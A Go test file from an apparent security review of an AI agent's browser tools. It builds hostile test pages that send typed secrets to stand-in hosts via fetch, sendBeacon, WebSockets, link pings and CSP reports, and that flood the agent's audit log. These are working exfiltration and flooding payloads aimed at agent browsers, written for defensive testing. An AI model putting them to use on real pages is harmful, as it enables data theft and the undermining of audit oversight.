package browser

// Re-review 7 (independent), real Chrome.
//
//   - typed text (an approved browser_type through the real tools) echoed by
//     the page into its URL, title, element names, WebSocket host and path,
//     frame and window names: what reaches the audit sink, the agent events
//     and returned errors;
//   - how many audit records one hostile page can produce (no dedupe or
//     rate limit), and how many inspection leaves it makes the proxy keep;
//   - page-initiated cross-origin POSTs that aren't fetch/XHR: hyperlink
//     auditing pings and CSP report-uri reports, to an APPROVED origin (so
//     only the write rules stop them).

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/sandeepbollavaram/vortex/internal/audit"
)

func TestRR7_TypedTextInRecordsEventsErrors(t *testing.T) {
	m := testManager(t)
	var amu sync.Mutex
	var audit []string
	m.OnEvent = func(_ *Session, e HistoryEntry) {
		b, _ := json.Marshal(e)
		amu.Lock()
		audit = append(audit, string(b))
		amu.Unlock()
	}
	a := newRR4(t)
	_, port, _ := strings.Cut(strings.TrimPrefix(a.srv.URL, "http://"), ":")
	a.pages["/p"] = fmt.Sprintf(`<!doctype html><title>t</title><label for=q>Search</label><input id=q name=q type=text>
<button id=b type=button style="display:block;width:160px;height:40px">Next</button>
<script>
const q = document.getElementById('q');
q.addEventListener('input', function () {
  const v = this.value;
  history.replaceState(null, '', '/p?q=' + encodeURIComponent(v));
  document.title = 'Results for ' + v;
  document.getElementById('b').setAttribute('aria-label', 'Next ' + v);
  window.name = v;
  const f = document.createElement('iframe'); f.name = v; f.src = 'about:blank'; document.body.appendChild(f);
  try { new WebSocket('ws://' + v + '.localhost:%[1]s/ws/' + v); } catch (e) {}
  try { new WebSocket('ws://127.0.0.1:%[1]s/ws/' + v); } catch (e) {}
  fetch('http://' + v + '.localhost:%[1]s/' + v).catch(()=>{});
  fetch('http://' + v + '.localhost:%[1]s/' + v, {method: 'POST', mode: 'no-cors', body: v}).catch(()=>{});
  const fr = document.createElement('iframe'); fr.src = 'http://' + v + '.localhost:%[1]s/' + v; document.body.appendChild(fr);
  try { navigator.sendBeacon('http://' + v + '.localhost:%[1]s/b', v); } catch (e) {}
});
</script>`, port)
	ctx, evs := runCtx("owner", "run-rr7")
	base := map[string]any{"session_id": "chat-rr7"}
	_, res, err := approveAndRun(t, ctx, toolByName(t, m, "browser_open"), map[string]any{"session_id": "chat-rr7", "url": a.srv.URL + "/p"})
	if err != nil {
		t.Fatal(err)
	}
	sid := res["browser_session"].(string)
	base["browser_session"] = sid
	s, err := m.Get(sid, Binding{Principal: "owner", RunID: "run-rr7"})
	if err != nil {
		t.Fatal(err)
	}
	sn, err := s.Snapshot(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	const secret = "typedsecret4713"
	tp := map[string]any{"session_id": "chat-rr7", "browser_session": sid, "ref": find(t, sn, "Search").Ref, "text": secret}
	treq, tres, terr := approveAndRun(t, ctx, toolByName(t, m, "browser_type"), tp)
	if terr != nil {
		t.Fatalf("type: %v", terr)
	}
	time.Sleep(2 * time.Second)
	// The next action's preview after the echo.
	sn2, err := s.Snapshot(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	var next Element
	for _, e := range sn2.Elements {
		if strings.HasPrefix(e.Name, "Next") {
			next = e
		}
	}
	_, cerr := toolByName(t, m, "browser_click").Execute(ctx, map[string]any{"session_id": "chat-rr7", "browser_session": sid, "ref": next.Ref})
	// And a stale execute of an earlier preview (records quote the page URL).
	_, _ = toolByName(t, m, "browser_snapshot").Execute(ctx, base)
	time.Sleep(time.Second)

	amu.Lock()
	gotAudit := append([]string(nil), audit...)
	amu.Unlock()
	for _, r := range gotAudit {
		if strings.Contains(strings.ToLower(r), secret) {
			t.Errorf("FINDING: typed text in an audit record: %s", r)
		}
	}
	if cerr != nil && strings.Contains(strings.ToLower(fmt.Sprint(cerr)), secret) {
		// The click asks (ApprovalError); its request is the approval shown
		// to a person, checked separately below.
		t.Logf("click request mentions the text (approval card): %.200s", cerr)
	}
	byType := map[string][]string{}
	for _, e := range *evs {
		b, _ := json.Marshal(e)
		if strings.Contains(strings.ToLower(string(b)), secret) {
			where := []string{}
			if strings.Contains(strings.ToLower(e.Label), secret) {
				where = append(where, "label")
			}
			if strings.Contains(strings.ToLower(e.Text), secret) {
				where = append(where, "text(title)")
			}
			if strings.Contains(strings.ToLower(e.Output), secret) {
				where = append(where, "output")
			}
			if e.Browser != nil {
				bb, _ := json.Marshal(e.Browser)
				if strings.Contains(strings.ToLower(string(bb)), secret) {
					where = append(where, "browser:"+clip(string(bb), 200))
				}
			}
			byType[string(e.Type)+"/"+e.Tool+"/"+e.Status] = append(byType[string(e.Type)+"/"+e.Tool+"/"+e.Status], strings.Join(where, ","))
		}
	}
	for k, v := range byType {
		t.Errorf("FINDING: typed text in agent events %s: %v", k, v)
	}
	// Approval records: the type request's own card (by design shows the
	// text) and its params (the "bound" JSON carries the text).
	bj, _ := treq.Params["bound"].(string)
	t.Logf("type approval: description has text=%v, preview has text=%v, params.bound has text=%v; result title=%v url=%v",
		strings.Contains(treq.Description, secret), strings.Contains(treq.Preview, secret), strings.Contains(bj, secret), tres["title"], tres["url"])
	rec := strings.ToLower(fmt.Sprint(rr4History(s, "websocket"), rr4History(s, "cross-origin-write"), rr4History(s, "navigation"), rr4History(s, "upstream")))
	t.Logf("history (ws/write/nav/upstream): %.600s", rec)
}

// One hostile page: cross-origin POSTs, WebSockets (ws and wss) to
// distinct never-approved hosts, and dialogs, for 4 seconds. Count what
// reaches the audit sink and what the proxy keeps.
func TestRR7_PageFloodsAuditSink(t *testing.T) {
	m := testManager(t)
	ca := newTestCA(t)
	m.upstreamRoots = ca.pool
	var counts sync.Map
	var total atomic.Int64
	m.OnEvent = func(_ *Session, e HistoryEntry) {
		total.Add(1)
		v, _ := counts.LoadOrStore(e.Kind+"."+e.Status, new(atomic.Int64))
		v.(*atomic.Int64).Add(1)
	}
	site := newTLSSite(t, ca, map[string]string{"/p": `<!doctype html><title>flood</title><script>
let i = 0;
const port = location.port;
const t0 = Date.now();
function burst() {
  if (Date.now() - t0 > 4000) return;
  for (let k = 0; k < 20; k++, i++) {
    fetch('https://w' + i + '.example.invalid/x', {method: 'POST', mode: 'no-cors', body: 'x'}).catch(()=>{});
    try { const w = new WebSocket('wss://s' + i + '.localhost:' + port + '/ws'); w.onerror = () => {}; } catch (e) {}
    try { const w = new WebSocket('wss://localhost:' + port + '/ws'); w.onerror = () => {}; } catch (e) {}
  }
  setTimeout(burst, 10);
}
burst();
let d = 0; const di = setInterval(() => { if (Date.now() - t0 > 4000) { clearInterval(di); return; } d++; alert(d); }, 5);
</script>`})
	s := rr4Open(t, m, site.srv.URL+"/p")
	start := time.Now()
	time.Sleep(6 * time.Second)
	px := s.px
	px.mu.Lock()
	once := len(px.once)
	px.mu.Unlock()
	px.ca.mu.Lock()
	leaves := len(px.ca.leaves)
	px.ca.mu.Unlock()
	var parts []string
	counts.Range(func(k, v any) bool {
		parts = append(parts, fmt.Sprintf("%s=%d", k, v.(*atomic.Int64).Load()))
		return true
	})
	t.Logf("in %v one page produced %d audit records: %s; history kept %d; proxy keeps %d inspection leaves and %d dedupe keys",
		time.Since(start).Round(time.Second), total.Load(), strings.Join(parts, " "), len(s.Info(true).History), leaves, once)
	if total.Load() > 500 {
		t.Logf("OBSERVED: a single page writes %d signed audit records in ~4s with no dedupe or rate limit", total.Load())
	}
}

// Pings and CSP reports are page-initiated cross-origin POSTs outside
// fetch/XHR; the destination B is APPROVED, so only the write rules stop them.
func TestRR7_PingAndCSPReportToApprovedOrigin(t *testing.T) {
	m := testManager(t)
	b := newRR4(t)
	B := localhostURL(b.srv.URL)
	a := newRR4(t)
	a.hdrs["/p"] = map[string]string{"Content-Security-Policy": "img-src 'none'; report-uri " + B + "/csp-report"}
	a.pages["/p"] = `<!doctype html><title>p</title><img src="/x.png">
<a id=l href="/q" ping="` + B + `/ping">ping</a>
<script>setTimeout(() => document.getElementById('l').click(), 300);</script>`
	s := rr4Open(t, m, a.srv.URL+"/p", B)
	time.Sleep(3 * time.Second)
	got := b.writes()
	t.Logf("B saw: %s", b.dump())
	t.Logf("history: %q", rr4History(s, "cross-origin-write"))
	for _, h := range got {
		t.Errorf("FINDING: a page-initiated cross-origin %s %s reached an approved origin (origin %q, body %q)", h.Method, h.Path, h.Origin, clip(h.Body, 80))
	}
}

// The same flood into a REAL signed audit log (an isolated file in the test's
// temp dir, as wireBrowser does): the log's one mutex and fsync per entry are
// shared with every other audit writer (approvals, D19 intent records), so a
// page's refusals delay them. Measures an unrelated Append's latency during
// the flood against a quiet baseline.
func TestRR7_PageFloodDelaysOtherAuditWriters(t *testing.T) {
	m := testManager(t)
	ca := newTestCA(t)
	m.upstreamRoots = ca.pool
	path := filepath.Join(t.TempDir(), "audit.log")
	al, err := audit.NewLog(path, []byte("rr7-test-key-0123456789abcdef0123"))
	if err != nil {
		t.Fatal(err)
	}
	var total atomic.Int64
	m.OnEvent = func(s *Session, e HistoryEntry) {
		total.Add(1)
		_ = al.Append(context.Background(), "owner", "browser."+e.Kind+"."+e.Status, s.ID,
			map[string]any{"run": s.Binding.RunID, "action_id": e.ActionID, "origin": e.Origin, "detail": e.Detail})
	}
	probe := func(n int) time.Duration {
		var worst time.Duration
		for i := 0; i < n; i++ {
			t0 := time.Now()
			_ = al.Append(context.Background(), "owner", "agent.intent", "probe", map[string]any{"i": i})
			if d := time.Since(t0); d > worst {
				worst = d
			}
			time.Sleep(50 * time.Millisecond)
		}
		return worst
	}
	quiet := probe(10)
	site := newTLSSite(t, ca, map[string]string{"/p": `<!doctype html><title>flood</title><script>
let i = 0; const t0 = Date.now();
function burst() {
  if (Date.now() - t0 > 8000) return;
  for (let k = 0; k < 40; k++, i++) fetch('https://w' + i + '.example.invalid/x', {method: 'POST', mode: 'no-cors', body: 'x'}).catch(()=>{});
  setTimeout(burst, 5);
}
burst();
</script>`})
	_ = rr4Open(t, m, site.srv.URL+"/p")
	busy := probe(60)
	fi, _ := os.Stat(path)
	var size int64
	if fi != nil {
		size = fi.Size()
	}
	t.Logf("audit records written by the page: %d (log %d KiB); an unrelated Append's worst latency: quiet %v, during the flood %v",
		total.Load(), size>>10, quiet.Round(time.Microsecond), busy.Round(time.Millisecond))
}
